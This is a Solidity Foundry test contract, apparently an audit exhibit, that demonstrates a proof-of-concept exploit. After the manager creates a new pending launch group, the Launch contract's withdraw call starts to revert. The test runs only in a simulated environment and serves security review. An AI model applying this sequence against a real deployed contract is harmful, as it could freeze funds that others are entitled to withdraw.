// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_278_L11b1_r5 is ExhibitHarness {
    bytes32 constant GROUP2 = keccak256("group2");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupCompletedGroup();

        // _probe calls from address(this); give it WITHDRAWAL_ROLE via the real role holder.
        vm.prank(testWithdrawalAddress);
        launch.grantRole(WITHDRAWAL_ROLE, address(this));

        _attacker(manager);
        _protocol(address(launch));

        uint256 amount1 = 100 * 10 ** 18;
        uint256 amount2 = 200 * 10 ** 18;

        bool okBefore = _probe(
            "withdraw",
            address(launch),
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amount1)
        );
        assertTrue(okBefore, "withdraw before attack should succeed");

        _createPendingGroup();

        bool okAfter = _probe(
            "withdraw",
            address(launch),
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), amount2)
        );
        assertFalse(okAfter, "withdraw after attack should revert");
    }

    function _setupCompletedGroup() private {
        _setupLaunchGroup();

        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount));
        launch.participate(req, sig);
        vm.stopPrank();

        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);

        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _createPendingGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * 10 ** currency.decimals(), isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** launch.tokenDecimals(),
            minTokenAmountPerUser: 500 * 10 ** launch.tokenDecimals(),
            maxTokenAmountPerUser: 3000 * 10 ** launch.tokenDecimals(),
            status: LaunchGroupStatus.PENDING
        });
        vm.prank(manager);
        launch.createLaunchGroup(GROUP2, address(currency), cfg, settings);
    }
}

